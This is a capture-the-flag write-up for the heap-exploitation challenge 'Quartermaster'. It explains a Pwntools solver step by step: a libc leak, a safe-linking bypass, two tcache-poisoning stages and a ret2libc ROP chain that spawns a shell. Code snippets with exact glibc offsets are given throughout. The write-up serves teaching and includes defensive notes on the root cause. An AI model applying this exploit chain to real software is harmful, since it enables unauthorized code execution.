# Quartermaster — OVERPASS 2026

**Category:** Pwn  
**Architecture:** x86-64 / AMD64  
**Target:** `vps3.ctf.bracken.sh:30011`  
**Runtime noted by the supplied solver:** glibc 2.39  
**Technique:** Unsorted-bin leak, tcache poisoning, `__environ` leak, stack return-address overwrite, ret2libc

## Challenge overview

Quartermaster is a heap-exploitation challenge. The supplied Pwntools solver interacts with a menu-driven allocator and uses stale slot access after freeing chunks. The exploit combines two independent information leaks with safe-linking-aware tcache poisoning to redirect an allocation first into libc data and then into the process stack.

The final step overwrites the saved return address from `main` with a small ROP chain that calls `system("/bin/sh")`. Once the program returns from its menu, the chain launches a shell and the solver requests the flag file.

This write-up follows the operations and offsets present in the uploaded `quartermaster_solve.py`. The challenge executable and the matching `libc.so.6` / `ld-linux-x86-64.so.2` files were not included with the files visible for this publication, so the explanation describes the exploit path evidenced by the solver rather than claiming an independent source-code audit of the binary.

## 1. Exploit interface

The solver wraps the challenge menu in five helpers:

| Menu choice | Solver helper | Operation used by the exploit |
|---|---|---|
| `1` | `alloc(size)` | Allocate a chunk of the requested size |
| `2` | `amend(index, data)` | Write bytes to a selected slot |
| `3` | `show(index, count)` | Read an exact number of raw bytes from a slot |
| `4` | `discard(index)` | Free the selected slot |
| `5` | `menu(5)` | Leave the menu and return from `main` |

A key property required by the exploit is that the solver can still address a slot after it has been freed: it reads freed chunk contents, modifies the tcache metadata, and frees the same slot again. Those operations provide the primitives needed for the later leaks and tcache poisoning.

The `show` helper uses `recvn(count)`, which is important because the leak is binary data rather than a printable line.

## 2. Leak the libc base through the unsorted bin

The first allocation is deliberately larger than the usual tcache size:

```python
alloc(0x500)  # slot 0
alloc(0x30)   # slot 1: guard chunk
discard(0)
unsorted_fd = u64(show(0, 8))
libc_base = unsorted_fd - 0x204b20
```

The second allocation is a guard chunk. It prevents the freed large chunk from simply merging with the top chunk. After slot 0 is freed, the unsorted-bin forward pointer is read back from the stale slot.

The solver subtracts the known `main_arena`-related offset `0x204b20` to calculate the libc base:

```python
LIBC_MAIN_ARENA_FD = 0x204b20
libc_base = unsorted_fd - LIBC_MAIN_ARENA_FD
assert libc_base & 0xfff == 0
```

The page-alignment assertion is a quick consistency check: a valid shared-library base should be aligned to a 0x1000-byte page boundary. If it fails, the leak or the assumed libc offset does not match the running target.

## 3. Recover the safe-linking mask

The next stage uses a 0x100-byte chunk:

```python
alloc(0x100)  # slot 2
discard(2)
heap_mask = u64(show(2, 8))
```

For a freed tcache chunk whose `next` pointer is NULL, glibc safe-linking stores the protected NULL value as:

```text
encoded_next = chunk_address >> 12
```

That value is the heap mask used by the solver. It is not the full heap address; it is the page-shifted value needed to encode a later tcache forward pointer.

The script then clears the tcache key field in the freed chunk and frees the slot again:

```python
amend(2, p64(heap_mask) + p64(0))
discard(2)
```

The first qword restores the encoded NULL link expected for the current freed chunk, while the second qword clears the tcache key value used by glibc's double-free detection. This is the bypass that lets the exploit create a duplicate tcache entry for the same chunk.

## 4. Poison tcache to read `__environ`

With the libc base known, the solver calculates the address of libc's `__environ` symbol and prepares an aligned target just before it:

```python
ENVIRON = 0x20bd58
environ_addr = libc_base + ENVIRON
environ_target = (environ_addr & ~0xf) - 0x20
```

The tcache forward pointer is safe-linked, so the desired target is XORed with the heap mask before being written into the freed chunk:

```python
amend(2, p64(environ_target ^ heap_mask))
alloc(0x100)  # slot 3: real heap chunk
alloc(0x100)  # slot 4: allocation at the poisoned target
```

The first allocation consumes the real tcache entry. The next allocation follows the poisoned link and returns a pointer at the prepared libc-adjacent target. The solver then reads through that allocation, calculates the offset to `__environ`, and extracts the stack pointer:

```python
environ_offset = environ_addr - environ_target
stack_environ = u64(
    show(4, environ_offset + 8)[environ_offset:environ_offset + 8]
)
assert (stack_environ >> 40) in range(0x7f, 0x80)
```

The assertion checks that the result resembles a canonical userspace stack address for the expected process layout. The leaked value gives the exploit a stack location without needing a separate stack disclosure.

## 5. Calculate the saved return address

The uploaded solver records that, for the libc layout it targets, the saved return address from `main` is 0x130 bytes below the value leaked from `__environ`:

```python
MAIN_RET_BELOW_ENVIRON = 0x130
saved_rip = stack_environ - MAIN_RET_BELOW_ENVIRON
stack_target = saved_rip & ~0xf
```

The target is rounded down to a 16-byte boundary. The tcache poisoning operation requires the fake allocation pointer to be suitably aligned, so the payload later begins with a short padding sequence between `stack_target` and the actual saved RIP.

This offset is specific to the process startup and libc build assumed by the supplied exploit. It should not be treated as a universal `__environ`-to-return-address distance.

## 6. Poison tcache a second time to reach the stack

The exploit now reuses the legitimate heap chunk in slot 3. The comment in the solver highlights an important detail: the original heap mask must be kept. After the first poisoning operation, the first qword of the freed chunk contains an encoded stale tcache head, not the original safe-linking mask.

The script therefore clears both qwords, frees the slot again, and writes the encoded stack target:

```python
discard(3)
amend(3, p64(0) + p64(0))
discard(3)
amend(3, p64(stack_target ^ heap_mask))
alloc(0x100)  # slot 5: real heap chunk
alloc(0x100)  # slot 6: stack allocation near saved RIP
```

As in the previous stage, the first allocation consumes the real heap chunk and the second returns the poisoned target. Slot 6 can now be used to write bytes at or just before the saved return address.

## 7. Build the ret2libc ROP chain

The ROP chain uses offsets from the same libc base leaked in the first stage:

| Symbol | Offset | Purpose |
|---|---:|---|
| `ret` | `0x28a92` | Align the stack for the function call |
| `pop rdi; ret` | `0x10c08d` | Place the first argument in RDI |
| `"/bin/sh"` | `0x1cc42f` | String passed to `system` |
| `system` | `0x58750` | Spawn the shell |
| `exit` | `0x47ba0` | Return target after `system` |

The chain is assembled with Pwntools:

```python
chain = flat(
    libc_base + 0x28a92,   # ret
    libc_base + 0x10c08d,  # pop rdi; ret
    libc_base + 0x1cc42f,  # /bin/sh
    libc_base + 0x58750,   # system
    libc_base + 0x47ba0,   # exit
    word_size=64,
)
```

The payload includes the alignment padding before the chain:

```python
payload = b'A' * (saved_rip - stack_target) + chain
assert len(payload) <= 0x100
amend(6, payload)
```

The leading `ret` gadget is used to satisfy the expected 16-byte stack alignment before entering `system`. The `pop rdi; ret` gadget then places the `/bin/sh` address into the first-argument register on AMD64.

## 8. Trigger the chain and request the flag

After writing the ROP chain, the solver exits the menu:

```python
menu(5)
io.recvuntil(b'mustered out.\n')
io.sendline(b'cat /tmp/flag; cat /flag 2>/dev/null')
io.interactive()
```

The program's return from `main` transfers control to the overwritten saved RIP, which begins the ROP chain. The shell command checks both common flag locations used by the challenge environment. Pwntools then switches to interactive mode so the response remains available in the terminal.

The uploaded solver contains the flag-reading command but does not embed the recovered flag string or a terminal transcript. For that reason, this page does not invent or display a flag value.

## 9. Running the supplied solver

The script uses Pwntools and supports both remote execution and a local smoke test.

Install Pwntools in a virtual environment:

```bash
python3 -m venv .venv
source .venv/bin/activate
python -m pip install pwntools
```

For a local run, place these files in the same directory:

```text
quartermaster
libc.so.6
ld-linux-x86-64.so.2
quartermaster_solve.py
```

Run against the remote CTF endpoint:

```bash
python3 quartermaster_solve.py
```

Run locally with the bundled dynamic loader and libc:

```bash
python3 quartermaster_solve.py LOCAL
```

The local mode invokes `ld-linux-x86-64.so.2` with `--library-path` set to the current directory, ensuring the challenge binary uses the matching local runtime files.

**Download the solver:** [quartermaster_solve.py](/downloads/quartermaster_solve.py)

## 10. Important offsets and portability

The exploit is tightly coupled to the target runtime. Its key offsets are:

| Constant | Value |
|---|---:|
| Unsorted-bin libc leak adjustment | `0x204b20` |
| `__environ` offset | `0x20bd58` |
| Saved RIP distance below `__environ` | `0x130` |
| `ret` gadget | `0x28a92` |
| `pop rdi; ret` gadget | `0x10c08d` |
| `/bin/sh` string | `0x1cc42f` |
| `system` | `0x58750` |
| `exit` | `0x47ba0` |

These are offsets, not absolute addresses. The exploit adds them to the runtime libc base recovered from the unsorted-bin leak. They must match the libc used by the target; changing libc versions or builds will generally invalidate one or more offsets.

## 11. Root cause and defensive notes

The exploit depends on allocator metadata and freed-slot operations remaining reachable through the menu. The practical impact is that the attacker can turn a stale freed-chunk reference into:

- A libc information disclosure through unsorted-bin metadata.
- A heap-address-derived safe-linking mask.
- A tcache duplicate / forward-pointer poisoning primitive.
- A read of `__environ` and therefore a stack pointer.
- A write near the saved return address and a control-flow hijack.

Defensive measures for an allocator-backed application include invalidating slot references immediately after free, rejecting repeated frees, validating slot state for every read and write, preventing writes to freed chunks, and avoiding any interface that exposes freed allocator metadata. Build hardening and modern glibc checks help, but they do not replace correct object-lifetime management.

## Conclusion

Quartermaster chains a libc leak, a safe-linking mask disclosure, and two tcache-poisoning stages. The first poisoned allocation reads `__environ` to derive a stack address; the second targets the saved return address from `main`. A libc-relative ROP chain then calls `system("/bin/sh")`, after which the solver asks the shell to print the flag.

The explanation and offsets above are grounded in the supplied solver. The challenge binary, matching runtime libraries, and original write-up were not present in the files available for this page, so binary-specific root-cause details and a verified flag transcript remain intentionally unclaimed.

---

**Scope:** This is a write-up for the authorized OVERPASS 2026 CTF challenge environment. Do not run the exploit against systems outside the competition or an explicitly authorized local lab.
